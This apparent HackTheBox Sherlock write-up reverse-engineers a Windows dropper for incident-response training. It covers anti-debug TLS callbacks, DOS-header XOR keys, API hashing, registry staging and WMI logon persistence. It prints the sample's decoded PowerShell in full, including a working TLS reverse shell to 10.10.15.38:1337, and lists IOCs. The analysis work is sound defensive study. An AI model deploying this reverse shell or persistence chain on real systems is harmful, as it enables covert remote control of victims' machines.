---
title: "HackTheBox — Kawmikaze (Sherlock)"
machine: "Kawmikaze"
image: /machines/kawmikaze.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Insane"
os: "Windows"
date: "2026-12-21"
tags: ["sherlock", "reverse-engineering", "malware-analysis", "windows", "pe", "xor", "anti-debug", "api-hashing", "wmi", "powershell", "aes", "tls", "c2", "persistence"]
summary: "An Insane Windows malware reverse-engineering Sherlock: a 40 KiB dropper derives its XOR key from the PE DOS header, detects INT3 breakpoints and the Procmon minifilter, stages an AES-encrypted PowerShell payload in HKCU\\Software\\Win32Cache, and installs a WMI logon-session subscription that launches a TLS reverse shell to 10.10.15.38:1337."
---

## Overview

**Kawmikaze** is an Insane Windows malware-analysis Sherlock. Following a breach at ShanoCorp, the IR team recovered a suspicious binary from an affected host. Event logs and Prefetch showed that it was executed with elevated privileges shortly after the endpoint protection was disabled. The zip contains one 40 KiB PE32+ executable, `Kawmikaze.exe` — no memory image, registry hive, or packet capture is provided. Everything must come from static reverse engineering of the sample itself.

The binary is a compact, self-contained dropper with several classic tradecraft layers:

1. **Anti-debug / anti-monitoring** — an `IsDebuggerPresent` gate in `main`, a TLS callback that checks whether the first byte of `main` was replaced with the `INT3` opcode `0xCC`, and a second TLS callback that enumerates filesystem minifilters looking for **Procmon**.
2. **String and data obfuscation** — a rolling XOR routine whose three-byte key (`run`) is read straight out of the executable's own DOS header.
3. **Import and API hiding** — `LoadLibraryA` plus a custom export-name hash resolver, so most Windows APIs never appear in the import table.
4. **Registry staging** — writes a 1,752-character Base64 `REG_SZ` under `HKCU\Software\Win32Cache\State`.
5. **WMI persistence** — creates `__EventFilter`, `CommandLineEventConsumer`, and `__FilterToConsumerBinding` objects so that a new logon session launches a hidden PowerShell command.
6. **Two-stage PowerShell payload** — the WMI command is an encoded script that brute-forces a four-letter AES passphrase against the registry blob and then executes an in-memory TLS reverse shell.

Everything below was recovered statically with `pefile`, `capstone`, Ghidra headless, and Python. The sample was never executed on the analysis host.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | Which opcode is checked as part of the first evasion technique? | `0xCC` |
| 2 | Which PE structure contains the value used by the malware to derive its decoding key? | `IMAGE_DOS_HEADER` |
| 3 | What string is used in a runtime check to evade a particular driver? | `procmon` |
| 4 | What type of obfuscation routine did the malware utilize? | `XOR` |
| 5 | What is the value of the decode key for the obfuscation? | `run` |
| 6 | What is the value of the decoy key? | `DOS` |
| 7 | What is the corrupted offset? (Hexadecimal value) | `0x6C` |
| 8 | Which hash is used to resolve the function pointer for `CoSetProxyBlanket`? | `0x79EF43A5` |
| 9 | Where on the host is the final encrypted payload stored? | `Software\Win32Cache\State` |
| 10 | Provide all values that cause the final payload to be activated. | `2, 3, 7, 10, 11` |
| 11 | Which encryption algorithm is utilized by the staged payload? | `AES` |
| 12 | What is the IV for the staged payload? | `00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F` |
| 13 | What is the decryption key for the staged payload? | `anti` |
| 14 | What is the IP address and port of the command-and-control (C2) server? | `10.10.15.38:1337` |

Task 3 is displayed in lowercase as `procmon` in the task list; the runtime comparison is against the uppercase minifilter name `PROCMON`.

## Artifact and extraction

```text
Kawmikaze.zip                 14,284 bytes
  Kawmikaze/Kawmikaze.exe     40,960 bytes
```

```bash
sha256sum Kawmikaze.zip
# 865597c4254926925f16ede999f6765c840a26bfb4a8cefe1e3b5749792d452d

mkdir kawmikaze && cd kawmikaze
7z x -p'hacktheblue' ~/Downloads/Kawmikaze.zip
sha256sum Kawmikaze/Kawmikaze.exe
# a01f7be2ad5b2808b7a42b68e8537a1cf25a8097c4dc60f42ed66a34c677d406
```

PE facts:

| Field | Value |
|---|---|
| Format | PE32+ console, AMD64 (`0x8664`) |
| Image base | `0x140000000` |
| Entry point RVA | `0x3040` (`0x140003040`) |
| Compile timestamp | `0x6A00F801` — Sun 10 May 2026 21:26:25 UTC |
| Size of image | `0xF000` |
| Sections | `.text`, `.rdata`, `.data`, `.pdata`, `.rsrc`, `.reloc` |
| Explicit imports | `KERNEL32`, `OLEAUT32`, `FLTLIB`, `VCRUNTIME140`, UCRT runtime/stdio/string/heap/math/locale |

The static import list is deliberately boring: `IsDebuggerPresent`, `GetModuleHandleW`, `VirtualProtect`, `lstrlenA`, `MultiByteToWideChar`, three FLTLIB filter-manager calls, and C runtime startup stubs. The interesting APIs — registry, WMI/COM, and `CoSetProxyBlanket` — are resolved at runtime. The `.rsrc` section only holds an `asInvoker` manifest.

The PE has a TLS directory at RVA `0x4780` whose callback array at `0x140004280` points to three callbacks: `0x140001BE0`, `0x140001C20` and `0x140001C50`. Those callbacks run before the entry point.

## Entry-point flow

```text
TLS callback 0 (0x140001BE0)  check first byte of main for 0xCC; if found add 7 to offset 0x140006080
TLS callback 1 (0x140001C20)  -> 0x1400011F0: enumerate FLTLIB minifilters for "PROCMON"
TLS callback 2 (0x140001C50)  if PROCMON was found, XOR-corrupt FUN_140001570 (the registry writer)
main (0x140001190)
  if IsDebuggerPresent(): return 0
  FUN_1400013E0()             resolve APIs through LoadLibraryA + hashed PEB export lookup
  GetModuleHandleW(NULL) + dword_140006080 -> key pointer stored at 0x14000B6F8
  FUN_140001570()             RegCreateKeyExW + RegSetValueExW staging
  FUN_140001720()             install WMI event filter, consumer and binding
  FUN_140001B80()             VirtualProtect(main, 500, RWX) then zero 500 bytes of main
```

A few details stand out. `main` itself is only 94 bytes and is wiped after the persistence is installed, so a memory scan after execution will not find the setup logic. The `GetModuleHandleW(NULL)` result is not used as a module handle: adding the dword at `0x140006080` turns it into a pointer into the executable's own DOS header, and the three bytes there become the XOR key. The process then exits normally.

## Tasks 1–3 — anti-debug, anti-driver checks and the PE key

### Task 1 — checked opcode: `0xCC`

`main` at `0x140001190` begins with a call through the IAT slot for `IsDebuggerPresent`; if that returns non-zero, `main` immediately returns zero and the dropper does nothing. That is the obvious first line of defence, but the more interesting check is the first TLS callback at `0x140001BE0`:

```asm
140001BE0  mov  [rsp+18h], r8
140001BE5  mov  [rsp+10h], edx
140001BE9  mov  [rsp+8], rcx
140001BEE  cmp  dword ptr [rsp+10h], 1      ; DLL_PROCESS_ATTACH
140001BF3  jne  140001C15
140001BF5  lea  rax, [rip-0A6Ch]            ; 0x140001190 = main
140001BFC  movzx eax, byte ptr [rax]        ; first opcode byte
140001BFF  cmp  eax, 0CCh                   ; INT3?
140001C04  jne  140001C15
140001C06  mov  eax, dword ptr [140006080h]
140001C0C  add  eax, 7
140001C0F  mov  dword ptr [140006080h], eax
140001C15  ret
```

A software breakpoint placed on `main` changes its first byte to `0xCC` (`INT3`). The callback detects that byte and adds 7 to the global at `0x140006080`. That global is later used to locate the decoding key. On a clean run it is `0x65`; with an `0xCC` breakpoint on `main` it becomes `0x6C`, pointing at `DOS` instead of `run` and silently breaking every XOR-decoded string.

Answer: **`0xCC`**.

### Task 2 — PE structure holding the key: `IMAGE_DOS_HEADER`

At `0x140006080` in `.data` the initial dword is `0x00000065`. In `main`:

```asm
call GetModuleHandleW(NULL)
...
mov  eax, dword ptr [140006080h]   ; 0x65
add  rcx, rax                      ; image base + 0x65
mov  qword ptr [14000B6F8h], rcx   ; global XOR key pointer
```

Adding `0x65` to the load base points into the **DOS header / DOS stub** — specifically the bytes `72 75 6E` (`"run"`) inside the message `This program cannot be run in DOS mode.` at file offsets `0x65–0x67`:

```text
00000060  74 20 62 65 20 72 75 6e  20 69 6e 20 44 4f 53 20   t be run in DOS
                                ^^ ^^ ^^
                                0x65: "run"
```

The malware abuses an ordinary string in `IMAGE_DOS_HEADER` as key material, so no obvious key blob exists in `.data`. The value is stored in `.data`, but the structure that contains the key bytes is the DOS header.

Answer: **`IMAGE_DOS_HEADER`**.

### Task 3 — runtime check against a driver: `procmon`

TLS callback 1 (`0x140001C20`) calls `FUN_1400011F0` on `DLL_PROCESS_ATTACH`. That function opens the filter-manager handle with `FLTLIB!FilterFindFirst`, walks every minifilter with `FilterFindNext`, and compares the 14-byte name field at offset `0x0E` of each `FILTER_FULL_INFORMATION` record against a string it builds from its own DOS header. The seven source bytes are read at image offsets:

```text
0x53 0x54 0x55 0x5B 0x59 0x55 0x5E
 0x70 0x72 0x6F 0x63 0x6D 0x6F 0x6E
```

Each byte has `0x20` subtracted and is widened to UTF-16LE:

```python
bytes([0x70,0x72,0x6F,0x63,0x6D,0x6F,0x6E]) - 0x20 -> b"procmon"
```

So the runtime check looks for the minifilter name **PROCMON**, the kernel component used by Process Monitor. If it matches, `DAT_14000B730` is set to `1`. TLS callback 2 (`0x140001C50`) then calls `VirtualProtect` on `FUN_140001570` (500 bytes, `PAGE_EXECUTE_READWRITE`) and XORs every byte with the first `0x40` bytes of the module's own DOS header, repeating modulo `0x40`. In other words, if Process Monitor is watching, the registry-staging function is decrypted/patched into garbage at load time. On a clean host without Procmon the function is left untouched and the dropper proceeds.

Answer: **`procmon`** (the compared buffer is uppercase `PROCMON`).

## Tasks 4–8 — XOR obfuscation, the decoy key, and API hashing

### Task 4 — obfuscation routine: `XOR`

`FUN_140002740(addr, length, key, keylen)` is a repeating-key XOR loop:

```c
for (i = 0; i < len; i++) {
    if (keylen <= j) j = 0;
    buf[i] ^= key[j++];
}
```

The sample does not store readable command strings: each encrypted blob remains in place and is XOR-decoded in memory immediately before use. The same routine protects the registry key/value names, the WMI query, and the whole encoded PowerShell command. The API-name resolver does not encrypt strings; it hides names by comparing hashes instead. The accepted answer is the cipher, **`XOR`**.

### Task 5 — decode key: `run`

The pointer stored at `0x14000B6F8` is `image_base + 0x65`; `FUN_140001570` passes that pointer to `FUN_140002740` with length `3`:

```text
file offset 0x65..0x67 = 72 75 6e = "run"
```

Decrypting the four protected buffers with `run` gives:

| Virtual address | Length | Plaintext |
|---|---:|---|
| `0x140006088` | `0x14` | `Software\Win32Cache` |
| `0x14000A124` | `6` | `State` |
| `0x14000A130` | `0x204` | `SELECT * FROM __InstanceCreationEvent ...` WMI query (UTF-16LE) |
| `0x1400060A0` | `0x4084` | `powershell.exe -nop -w hidden -EncodedCommand ...` (UTF-16LE) |

The key passed to the XOR routine is **`run`**. The longer `SHA-256`/AES key discussed below is a different, second-stage key derived by PowerShell.

### Task 6 — decoy key: `DOS`

When the `INT3` check succeeds, callback 0 turns the offset `0x65` into `0x6C`. Three bytes at file offset `0x6C` are:

```text
0000006C  44 4F 53   "DOS"
```

This is the decoy: with a breakpoint on `main`, the key becomes `DOS` and the resulting decoded strings make no sense. The callback changes a pointer, not the bytes on disk, so a static analyst who never checks the TLS callback might not notice why dynamic analysis produces garbage.

Answer: **`DOS`**.

### Task 7 — corrupted offset: `0x6C`

The dword at `0x140006080` starts as `0x65` and is modified in memory only if a debugger breakpoint is detected. `0x65 + 7 = 0x6C`. That corrupted offset points at the `DOS` decoy key. The accepted answer is the corrupted value **`0x6C`** (written `0x6C` in the task's answer list).

### Task 8 — hash for `CoSetProxyBlanket`: `0x79EF43A5`

The dropper hides its APIs with a deterministic 32-bit hash. `FUN_140002670` hashes an export name; `FUN_1400027F0` walks the target module's export directory and returns the address whose name hashes to the requested value. `FUN_1400029B0` hashes module names (uppercased) while walking the PEB loader list. Reimplementing `FUN_140002670`:

```python
def htb_hash(name: str) -> int:
    h = 0
    for ch in name:
        h = ((h + ord(ch)) * 0x81) & 0xFFFFFFFF
        h ^= h >> 6
    x = (h * 9) & 0xFFFFFFFF
    return ((x ^ (x >> 11)) * 0x8001) & 0xFFFFFFFF

htb_hash("CoSetProxyBlanket")   # 0x79ef43a5
```

The resolver calls `0x1400027F0(combase_handle, 0x79EF43A5)` and stores the result in `DAT_14000B728`. The API hash table in `FUN_1400013E0` also resolves `CoInitializeEx` (`0xFEC09088`), `CoInitializeSecurity` (`0xE91319BB`), `CoCreateInstance` (`0x2E5E4CF0`), `CoUninitialize` (`0x492E0F1F`), `LoadLibraryA` (`0x19F0EEAF`), the ADVAPI32 registry functions and the OLEAUT32 BSTR helpers. `CoSetProxyBlanket` is needed to set the WMI proxy security on the `IWbemServices` object before creating the permanent event subscription.

Answer: **`0x79EF43A5`**.

## Tasks 9–10 — registry staging and WMI activation

### Task 9 — where the encrypted payload lives: `Software\Win32Cache\State`

`FUN_140001570` is the routine that callback 2 corrupts when Procmon is present. It decodes `Software\Win32Cache` and `State`, converts both to wide strings with `MultiByteToWideChar`, and calls the dynamically resolved ADVAPI32 functions:

```text
RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Win32Cache", ...,
                KEY_ALL_ACCESS-ish access, ..., &hKey, ...)
RegSetValueExW(hKey, L"State", 0, REG_SZ,
               (const BYTE *)0x14000A340, (wcslen(0x14000A340) + 1) * 2)
RegCloseKey(hKey)
```

The data pointer is the wide Base64 string at virtual address `0x14000A340` in `.data`. It is exactly **1,752 characters** long (3,506 bytes including the UTF-16 NUL), so the final encrypted payload is stored in the registry as the `State` value of `HKCU\Software\Win32Cache`.

```text
1,752-char state value starts: IlMxcfhkeRpZ6KtOd98d5Ag4BvoLStiOPGB1jrpVUyQZrs+ackvBlQMqrkdGz+AmiBV0k...
decodes to 1,312 ciphertext bytes, SHA-256 9c29e03c72197f3a0a67f128b0cefe9e7a54b99a4fde3fc7e5c28c4d63081433
```

The task expects the three-part path without the hive root: **`Software\Win32Cache\State`**.

### Task 10 — values that activate the final payload: `2, 3, 7, 10, 11`

`FUN_140001720` decodes the WMI/WQL query from `0x14000A130` and the long PowerShell command from `0x1400060A0`. It uses COM/WMI (`CoInitializeEx`, `CoInitializeSecurity`, `CoCreateInstance`, `CoSetProxyBlanket`) to connect to the `ROOT\subscription` namespace and installs three permanent WMI objects:

| WMI class | Name / value |
|---|---|
| `__EventFilter` | `Name = "Win32CacheState"`, `QueryLanguage = "WQL"`, `EventNamespace = "Root\Cimv2"` |
| `CommandLineEventConsumer` | `Name = "Win32CacheResult"`, `CommandLineTemplate = powershell.exe -nop -w hidden -EncodedCommand <base64>`, `RunInteractively = False` |
| `__FilterToConsumerBinding` | `Filter = __EventFilter.Name="Win32CacheState"`, `Consumer = CommandLineEventConsumer.Name="Win32CacheResult"` |

The decoded event query is:

```sql
SELECT * FROM __InstanceCreationEvent WITHIN 5
WHERE TargetInstance ISA 'Win32_LogonSession'
  AND (TargetInstance.LogonType = 2
    OR TargetInstance.LogonType = 3
    OR TargetInstance.LogonType = 7
    OR TargetInstance.LogonType = 10
    OR TargetInstance.LogonType = 11)
```

The binding fires the PowerShell command whenever a new `Win32_LogonSession` instance appears with one of those logon types:

| LogonType | Meaning |
|---:|---|
| 2 | Interactive (local console logon) |
| 3 | Network (e.g. SMB/network logon) |
| 7 | Unlock |
| 10 | RemoteInteractive (RDP / Terminal Services) |
| 11 | CachedInteractive (cached domain credentials) |

Answer: **`2, 3, 7, 10, 11`**.

## Tasks 11–14 — AES stage, brute-forced passphrase, and C2

The long command at `0x1400060A0` is 8,258 wide characters:

```text
powershell.exe -nop -w hidden -EncodedCommand JABFAHIAcgBvAHIAQQBjAHQAaQBvAG4AUAByAGUAZgBlAHIAZQBuAGMAZQAgAD0AIAAiAFMAaQBsAGUAbgB0AGwAeQBDAG8AbgB0AGkAbgB1AGUAIgAKACQAYwBoAGEAcgBzACAAPQAgACcAYQBiAGMAZABlAGYAZwBoAGkAagBrAGwAbQBuAG8AcABxAHIAcwB0AHUAdgB3AHgAeQB6ACcALgBUAG8AQwBoAGEAcgBBAHIAcgBhAHkAKAApAAoA...
```

Decoding the Base64 between `-EncodedCommand` and the end as UTF-16LE produces a **3,079-byte** PowerShell script (`SHA-256 942173e07f2b57b9249faa3d1181aa5813bf7ce9b7eaa5a70563ab0c458f538f`):

```powershell
$ErrorActionPreference = "SilentlyContinue"
$chars = 'abcdefghijklmnopqrstuvwxyz'.ToCharArray()
$aes = [Security.Cryptography.Aes]::Create()
$aes.IV  = [byte[]](0..15)
$sha256 = [System.Security.Cryptography.SHA256]::Create()
$md5 = [System.Security.Cryptography.MD5]::Create()
$expected = "F2571E71A503A7FF80A7A603CE0C1965"
$registry = (Get-ItemProperty `
    -Path "HKCU:\Software\Win32Cache" `
    -Name "State").State

$encrypted = [Convert]::FromBase64String($registry)

function Win32ResolveState {
      foreach ($c1 in $chars) {
              foreach ($c2 in $chars) {
                      foreach ($c3 in $chars) {
                              foreach ($c4 in $chars) {
                                      $memoryStream = $null
                                      $cryptoStream = $null
                                      $streamReader = $null
                                      try {
                                              $bytes = [Text.Encoding]::UTF8.GetBytes("$c1$c2$c3$c4")
                                              $hash = $sha256.ComputeHash($bytes)
                                              $aes.Key = $hash[0..15]
                                              $memoryStream = New-Object IO.MemoryStream(,$encrypted)
                                              $cryptoStream = New-Object Security.Cryptography.CryptoStream($memoryStream,$aes.CreateDecryptor(),[Security.Cryptography.CryptoStreamMode]::Read)
                                              $streamReader = New-Object IO.StreamReader($cryptoStream)
                                              $plaintext = $streamReader.ReadToEnd()
                                              $finalBytes = [Text.Encoding]::UTF8.GetBytes($plaintext)
                                              $finalHash = $md5.ComputeHash($finalBytes)
                                              $finalHashHex = [BitConverter]::ToString($finalHash).Replace("-", "")
                                              if ($finalHashHex -eq $expected) {
                                                      return $plaintext
                                              }
                                      }
                                      catch { continue }
                                      finally {
                                              if ($streamReader) { $streamReader.Close() }
                                              if ($cryptoStream) { $cryptoStream.Close() }
                                              if ($memoryStream) { $memoryStream.Close() }
                                      }
                              }
                      }
              }
      }
}

$out = Win32ResolveState
$aes.Dispose()
$sha256.Dispose()
$md5.Dispose()
if ($out) {
      $finalPayloadBytes = [Convert]::FromBase64String($out)
      $finalPayload = [Text.Encoding]::UTF8.GetString($finalPayloadBytes)
      Invoke-Expression $finalPayload
}
```

### Task 11 — encryption algorithm: `AES`

The staged registry payload is encrypted with .NET `Aes` — **AES in CBC mode with PKCS#7 padding**. The script derives the key from a four-lowercase-letter candidate: `key = SHA256(UTF8(candidate))[0..15]` (a 16-byte AES-128 key), decrypts the registry blob, and accepts the candidate when the MD5 of the UTF-8 plaintext equals `F2571E71A503A7FF80A7A603CE0C1965`.

Answer: **`AES`**.

### Task 12 — IV: `00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F`

The script sets `$aes.IV = [byte[]](0..15)`, i.e. the 16-byte sequence from `0x00` through `0x0F`.

Answer: **`00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F`**.

### Task 13 — passphrase: `anti`

Brute-forcing all 26^4 = 456,976 four-letter lowercase candidates with `AES-128-CBC`, `IV = 00..0F`, and the MD5 check yields exactly one match:

```text
passphrase          anti
SHA-256("anti")     0650235331babae2f466a7f1ac5e0ec4fa581d2051dde9806207bdb46e43674b
AES-128 key         0650235331babae2f466a7f1ac5e0ec4
plaintext length    1,296 characters of Base64
plaintext MD5       f2571e71a503a7ff80a7a603ce0c1965  (matches $expected)
plaintext SHA-256   42c359bfd615de7e41471bbf2ae322fbf5a5b88ea662e6b5a5e6f289bda68a37
```

The plaintext is itself Base64. Decoding it gives the 972-byte final PowerShell payload (`SHA-256 18b4418d672ebe3697632af741214ea33a1c8e9856f2eebe63b56f3dbb423715`):

```powershell
$sslProtocols = [System.Security.Authentication.SslProtocols]::Tls12; $TCPClient = New-Object Net.Sockets.TCPClient('10.10.15.38', 1337);$NetworkStream = $TCPClient.GetStream();$SslStream = New-Object Net.Security.SslStream($NetworkStream,$false,({$true} -as [Net.Security.RemoteCertificateValidationCallback]));$SslStream.AuthenticateAsClient('cloudflare-dns.com',$null,$sslProtocols,$false);if(!$SslStream.IsEncrypted -or !$SslStream.IsSigned) {$SslStream.Close();exit}$StreamWriter = New-Object IO.StreamWriter($SslStream);function WriteToStream ($String) {[byte[]]$script:Buffer = New-Object System.Byte[] 4096 ;$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()};WriteToStream '';while(($BytesRead = $SslStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()
```

The passphrase used as the Task 13 answer is **`anti`**.

### Task 14 — C2 endpoint: `10.10.15.38:1337`

The final payload is an in-memory PowerShell reverse shell. It opens a `TcpClient` to **`10.10.15.38` on port `1337`**, wraps the stream in `SslStream`, forces **TLS 1.2**, and calls `AuthenticateAsClient("cloudflare-dns.com", ...)` for SNI masquerading. The certificate-validation callback always returns `$true`. It then sends the prompt `SHELL> `, reads up to 4096 bytes per command, strips the trailing byte, executes the command with `Invoke-Expression`, and writes stdout back over the encrypted channel.

Answer: **`10.10.15.38:1337`**.

## Reproducer

This standalone script extracts the XOR strings, decrypts the WMI query and encoded command, extracts the 1,752-character registry blob from the executable, recovers the `anti` passphrase, and prints the final payload:

```python
import base64, hashlib, itertools, struct
import pefile
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

pe = pefile.PE("Kawmikaze/Kawmikaze.exe")
base = pe.OPTIONAL_HEADER.ImageBase
def rd(va, n): return pe.get_data(va - base, n)

# Runtime XOR key: dword at 0x140006080 -> offset 0x65 in IMAGE_DOS_HEADER
off = struct.unpack("<I", rd(0x140006080, 4))[0]     # 0x65
key = rd(base + off, 3)                               # b"run"
def unxor(va, n):
    return bytes(c ^ key[i % len(key)] for i, c in enumerate(rd(va, n)))

print("key offset", hex(off), "key", key)              # 0x65 b'run'
print("key", unxor(0x140006088, 0x14).rstrip(b"\0"))   # Software\Win32Cache
print("value", unxor(0x14000a124, 6).rstrip(b"\0"))    # State
print("query", unxor(0x14000a130, 0x204).decode("utf-16le").rstrip("\0"))
cmd = unxor(0x1400060a0, 0x4084).decode("utf-16le").rstrip("\0")
ps1 = base64.b64decode(cmd.split(" -EncodedCommand ")[1]).decode("utf-16le")
print(ps1)

# The wide REG_SZ written to HKCU\Software\Win32Cache\State
state = rd(0x14000a340, 0x1000).decode("utf-16le").split("\0")[0]   # 1752 chars
ct = base64.b64decode(state)                                        # 1312 bytes
iv = bytes(range(16))
expected = "f2571e71a503a7ff80a7a603ce0c1965"
for t in itertools.product("abcdefghijklmnopqrstuvwxyz", repeat=4):
    candidate = "".join(t)
    aes_key = hashlib.sha256(candidate.encode()).digest()[:16]
    dec = Cipher(algorithms.AES(aes_key), modes.CBC(iv)).decryptor()
    pt = dec.update(ct) + dec.finalize()
    pad = pt[-1]
    if 1 <= pad <= 16 and pt[-pad:] == bytes([pad]) * pad and hashlib.md5(pt[:-pad]).hexdigest() == expected:
        print("stage key", candidate)                              # anti
        print(base64.b64decode(pt[:-pad]).decode("utf-8"))         # final PowerShell payload
        break
```

For a quick check of the API-hash answer:

```python
def htb_hash(name):
    h = 0
    for ch in name:
        h = ((h + ord(ch)) * 0x81) & 0xffffffff
        h ^= h >> 6
    x = (h * 9) & 0xffffffff
    return ((x ^ (x >> 11)) * 0x8001) & 0xffffffff

print(hex(htb_hash("CoSetProxyBlanket")))   # 0x79ef43a5
```

## Detection opportunities and IOCs

| Type | Indicator |
|---|---|
| File | `Kawmikaze.exe` — SHA-256 `a01f7be2ad5b2808b7a42b68e8537a1cf25a8097c4dc60f42ed66a34c677d406` |
| Registry | `HKCU\Software\Win32Cache` value `State` — a suspicious 1,752-character Base64 `REG_SZ` |
| WMI | `__EventFilter.Name="Win32CacheState"`, `CommandLineEventConsumer.Name="Win32CacheResult"`, matching `__FilterToConsumerBinding` |
| WMI query | `__InstanceCreationEvent WITHIN 5` for `Win32_LogonSession` with `LogonType` 2, 3, 7, 10 or 11 |
| Process | `powershell.exe -nop -w hidden -EncodedCommand <Base64>` launched by the WMI consumer |
| Network | TCP `10.10.15.38:1337`, TLS 1.2, SNI `cloudflare-dns.com`, interactive `SHELL> ` prompt |
| Anti-analysis | `IsDebuggerPresent`, `0xCC` check on `main`, FLTLIB minifilter enumeration for `PROCMON` |

The dropper combines WMI event-subscription persistence with registry-staged, encrypted PowerShell and a fileless TLS reverse shell. The registry value is not plaintext and the WMI consumer command is a long encoded blob, so hunting should look for the WMI object names, the `HKCU\Software\Win32Cache` key, and hidden encoded PowerShell spawned by `WmiPrvSE.exe` after a logon event.

## Lessons learned

- **TLS callbacks run before `main`.** The `INT3` check and the Procmon minifilter enumeration happen in TLS callbacks, not in the entry point. A breakpoint on `main` silently switches the XOR key from `run` to `DOS`.
- **PE headers are data too.** The three-byte key `run` is hidden in the DOS stub at offset `0x65`; the global at `0x140006080` is both a pointer offset and a tamper target (`+7` → `0x6C`).
- **API hashing still needs a resolver.** The `LoadLibraryA` calls for `ADVAPI32.DLL`, `COMBASE.DLL`, and `OLEAUT32.DLL` expose the high-level intent, then the hash table (`CoInitializeEx`, `CoInitializeSecurity`, `CoCreateInstance`, `CoSetProxyBlanket`, registry functions) reveals the WMI and registry persistence.
- **The registry blob is not the last stage.** `State` decrypts with a tiny four-letter passphrase (`anti`) whose SHA-256 prefix is the AES key; the recovered plaintext is another Base64-encoded PowerShell script, which then opens the real TLS reverse shell.
- **WMI event persistence is quiet and fileless.** Nothing needs to be written to disk beyond the registry value and the WMI repository objects; the first interactive, network, unlock, RDP, or cached logon after setup triggers the hidden PowerShell consumer.
